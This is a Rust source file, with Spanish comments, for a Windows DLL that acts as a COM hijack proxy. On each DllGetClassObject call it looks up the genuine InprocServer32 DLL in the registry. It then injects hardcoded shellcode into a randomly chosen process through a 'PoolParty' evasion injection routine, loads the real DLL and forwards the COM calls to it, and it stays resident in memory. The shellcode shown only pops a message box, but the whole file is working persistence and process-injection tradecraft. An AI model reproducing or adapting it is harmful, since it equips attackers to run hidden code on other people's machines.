#![allow(non_snake_case)]

use core::ffi::c_void;
use core::ptr;
use std::sync::OnceLock;
use zada_xor::com::base::{CLASS_E_CLASSNOTAVAILABLE, E_FAIL};
use zada_xor::com::inprocserver32::dll_get_class_object::*;
use zada_xor::com::inprocserver32::dll_registry_server::*;
use zada_xor::com::inprocserver32::dll_unregister_server::*;
use zada_xor::miscdll::combase::co_create_instance::E_POINTER;
use zada_xor::miscdll::combase::co_initialize_ex::S_FALSE;
use zada_xor::nt::kernel_objects::close::nt_close;
use zada_xor::nt::loader::ldr_load_dll::*;
use zada_xor::nt::registry::nt_open_key::*;
use zada_xor::nt::registry::nt_query_value_key::*;
use zada_xor::nt::types::{CLSID, HANDLE, HRESULT, REFCLSID, REFIID, UNICODE_STRING};
use zada_xor::techniques::evasion::process_inyection::poolparty_inyect_random_process::*;

use zada_xor::unicode_string_dyn;

// CLSID recibido dinámicamente desde DllGetClassObject
static ACTIVE_CLSID: OnceLock<CLSID> = OnceLock::new();
static mut TARGET_DLL: HANDLE = ptr::null_mut();



#[unsafe(no_mangle)]
pub extern "system" fn DllMain(
    _hinst_dll: *mut c_void,
    fdw_reason: u32,
    _lpv_reserved: *mut c_void,
) -> i32 {
    match fdw_reason {
        DLL_PROCESS_ATTACH => {
            // no hacemos nada, no necesitamos hacer nada, el payload va en dllgetclassobject
        }
        DLL_THREAD_ATTACH => {}
        DLL_THREAD_DETACH => {}
        DLL_PROCESS_DETACH => {}
        _ => {}
    }

    1
}

#[unsafe(no_mangle)]
pub extern "system" fn DllGetClassObject(
    rclsid: REFCLSID, //aqui viene el clsid
    riid: REFIID,
    ppv: *mut *mut c_void,
) -> HRESULT {
    if ppv.is_null() {
        return E_POINTER;
    }
    unsafe {
        *ppv = ptr::null_mut();
    }

    if rclsid.is_null() || riid.is_null() {
        return CLASS_E_CLASSNOTAVAILABLE;
    }

    let clsid = unsafe { *rclsid };
    let active_clsid = ACTIVE_CLSID.get_or_init(|| clsid); //obtenemos el clsid

    let hklm_subkey = format!(
        "\\Registry\\Machine\\Software\\Classes\\CLSID\\{}\\InprocServer32",
        active_clsid
    );
    unicode_string_dyn!(hklm_unicode, hklm_subkey);

    let dll_path_name = match nt_open_key(
        &hklm_unicode,
        KEY_READ | KEY_WOW64_64KEY,
        std::ptr::null_mut(),
    ) {
        Ok(handle) => {
            let res = nt_query_value_key_string(handle, &UNICODE_STRING::default()); // hacemos qury a inprocserver32 de hklm para ver la ruta de la dll real para luego proxificarla
            let _ = nt_close(handle);
            match res {
                Ok(val) => val,
                Err(_) => return CLASS_E_CLASSNOTAVAILABLE,
            }
        }
        Err(_) => return CLASS_E_CLASSNOTAVAILABLE,
    };

    unicode_string_dyn!(dll_unicode, dll_path_name);
    let mut dll_handle: HANDLE = std::ptr::null_mut();

    let shellcode: &[u8] = &[
        0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, 0x48, 0x8B, 0x40, 0x18, 0x48, 0x8B,
        0x40, 0x20, 0x48, 0x8B, 0x00, 0x48, 0x8B, 0x00, 0x48, 0x8B, 0x58, 0x20, 0x8B, 0x53, 0x3C,
        0x48, 0x01, 0xDA, 0x8B, 0x92, 0x88, 0x00, 0x00, 0x00, 0x48, 0x01, 0xDA, 0x8B, 0x72, 0x20,
        0x48, 0x01, 0xDE, 0x48, 0xC7, 0xC1, 0xFF, 0xFF, 0xFF, 0xFF, 0x48, 0xFF, 0xC1, 0xAD, 0x48,
        0x01, 0xD8, 0x81, 0x38, 0x47, 0x65, 0x74, 0x50, 0x75, 0xF1, 0x81, 0x78, 0x04, 0x72, 0x6F,
        0x63, 0x41, 0x75, 0xE8, 0x81, 0x78, 0x08, 0x64, 0x64, 0x72, 0x65, 0x75, 0xDF, 0x8B, 0x72,
        0x24, 0x48, 0x01, 0xDE, 0x66, 0x8B, 0x0C, 0x4E, 0x8B, 0x72, 0x1C, 0x48, 0x01, 0xDE, 0x8B,
        0x14, 0x8E, 0x48, 0x01, 0xDA, 0x49, 0x89, 0xD4, 0x8B, 0x53, 0x3C, 0x48, 0x01, 0xDA, 0x8B,
        0x92, 0x88, 0x00, 0x00, 0x00, 0x48, 0x01, 0xDA, 0x8B, 0x72, 0x20, 0x48, 0x01, 0xDE, 0x48,
        0xC7, 0xC1, 0xFF, 0xFF, 0xFF, 0xFF, 0x48, 0xFF, 0xC1, 0xAD, 0x48, 0x01, 0xD8, 0x81, 0x38,
        0x4C, 0x6F, 0x61, 0x64, 0x75, 0xF1, 0x81, 0x78, 0x04, 0x4C, 0x69, 0x62, 0x72, 0x75, 0xE8,
        0x81, 0x78, 0x08, 0x61, 0x72, 0x79, 0x41, 0x75, 0xDF, 0x8B, 0x72, 0x24, 0x48, 0x01, 0xDE,
        0x66, 0x8B, 0x0C, 0x4E, 0x8B, 0x72, 0x1C, 0x48, 0x01, 0xDE, 0x8B, 0x14, 0x8E, 0x48, 0x01,
        0xDA, 0x49, 0x89, 0xD5, 0x48, 0x83, 0xEC, 0x28, 0x48, 0x8D, 0x0D, 0x2E, 0x00, 0x00, 0x00,
        0x41, 0xFF, 0xD5, 0x48, 0x89, 0xC1, 0x48, 0x8D, 0x15, 0x2C, 0x00, 0x00, 0x00, 0x41, 0xFF,
        0xD4, 0x48, 0x31, 0xC9, 0x48, 0x8D, 0x15, 0x31, 0x00, 0x00, 0x00, 0x4C, 0x8D, 0x05, 0x24,
        0x00, 0x00, 0x00, 0x4D, 0x31, 0xC9, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x28, 0x31, 0xC0, 0xC3,
        0x00, 0x75, 0x73, 0x65, 0x72, 0x33, 0x32, 0x2E, 0x64, 0x6C, 0x6C, 0x00, 0x4D, 0x65, 0x73,
        0x73, 0x61, 0x67, 0x65, 0x42, 0x6F, 0x78, 0x41, 0x00, 0x41, 0x76, 0x69, 0x73, 0x6F, 0x00,
        0x50, 0x6F, 0x6F, 0x6C, 0x50, 0x61, 0x72, 0x74, 0x79, 0x00,
    ];

    let hashed_process_names = vec![
        0xe62d4207, 0x12fcf148, 0xcab1b513, 0x3a473660, 0xb7f73985, 0x9ca920d1, 0xe68c7ba9,
    ];

    match poolparty_inyect_random_process(hashed_process_names, shellcode) {
        Ok(_) => { },
        Err(e) => { },
    };

    match ldr_load_dll( //cargamos la dll real de hklm
        std::ptr::null(),
        std::ptr::null_mut(),
        &dll_unicode,
        &mut dll_handle,
    ) {
        Ok(_) => unsafe { TARGET_DLL = dll_handle },
        Err(_) => return CLASS_E_CLASSNOTAVAILABLE,
    }


    match dll_get_class_object(dll_handle as *const u8, rclsid, riid, ppv){ //proxificamos la llamada a la dll real
        Ok(hr) => hr,
        Err(_) => E_FAIL,
    }

    
}

#[unsafe(no_mangle)]
pub extern "system" fn DllCanUnloadNow() -> HRESULT {
    return S_FALSE; //devolvemos siempre false para que no se descargue de memoria
}

#[unsafe(no_mangle)]
pub extern "system" fn DllRegisterServer() -> HRESULT {
    let base = unsafe { TARGET_DLL };
    if base.is_null() {
        return E_FAIL;
    }
    match dll_register_server(base as *const u8) {//proxificamos la llamada a la dll real
        Ok(hr) => hr,
        Err(_) => E_FAIL,
    }
}

#[unsafe(no_mangle)]
pub extern "system" fn DllUnregisterServer() -> HRESULT {
    let base = unsafe { TARGET_DLL };
    if base.is_null() {
        return E_FAIL;
    }
    match dll_unregister_server(base as *const u8) {//proxificamos la llamada a la dll real
        Ok(hr) => hr,
        Err(_) => E_FAIL,
    }
}
